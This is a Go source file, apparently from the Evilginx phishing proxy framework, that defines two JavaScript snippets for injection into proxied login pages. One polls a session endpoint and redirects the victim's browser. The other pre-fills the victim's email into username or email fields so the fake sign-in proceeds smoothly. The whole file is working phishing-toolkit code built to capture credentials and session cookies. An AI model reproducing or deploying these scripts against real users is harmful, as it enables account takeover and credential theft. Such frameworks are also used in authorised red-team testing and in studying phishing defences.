package core

const DYNAMIC_REDIRECT_JS = `
function getRedirect(sid) {
	var url = "/s/" + sid;
	console.log("fetching: " + url);
	fetch(url, {
		method: "GET",
		headers: {
			"Content-Type": "application/json"
		},
		credentials: "include"
	})
		.then((response) => {

			if (response.status == 200) {
				return response.json();
			} else if (response.status == 408) {
				console.log("timed out");
				getRedirect(sid);
			} else {
				throw "http error: " + response.status;
			}
		})
		.then((data) => {
			if (data !== undefined) {
				console.log("api: success:", data);
				top.location.href=data.redirect_url;
			}
		})
		.catch((error) => {
			console.error("api: error:", error);
			setTimeout(function () { getRedirect(sid) }, 10000);
		});
}
getRedirect('{session_id}');
`

const EMAIL_AUTOFILL_JS = `
(function(){
  function fill(){
    var sel=['input[type=email]','input[name=username]','input[name=email]','input[id=username]','input[id=email]','input[autocomplete=username]','input[autocomplete=email]'];
    var f=null;
    for(var i=0;i<sel.length&&!f;i++){f=document.querySelector(sel[i]);}
    if(!f||!window.__evilginx_email)return;
    var setter=Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype,'value').set;
    setter.call(f,window.__evilginx_email);
    f.dispatchEvent(new Event('input',{bubbles:true}));
    f.dispatchEvent(new Event('change',{bubbles:true}));
    f.dispatchEvent(new Event('blur',{bubbles:true}));
  }
  if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',fill);}else{fill();}
  setTimeout(fill,800);
})();
`
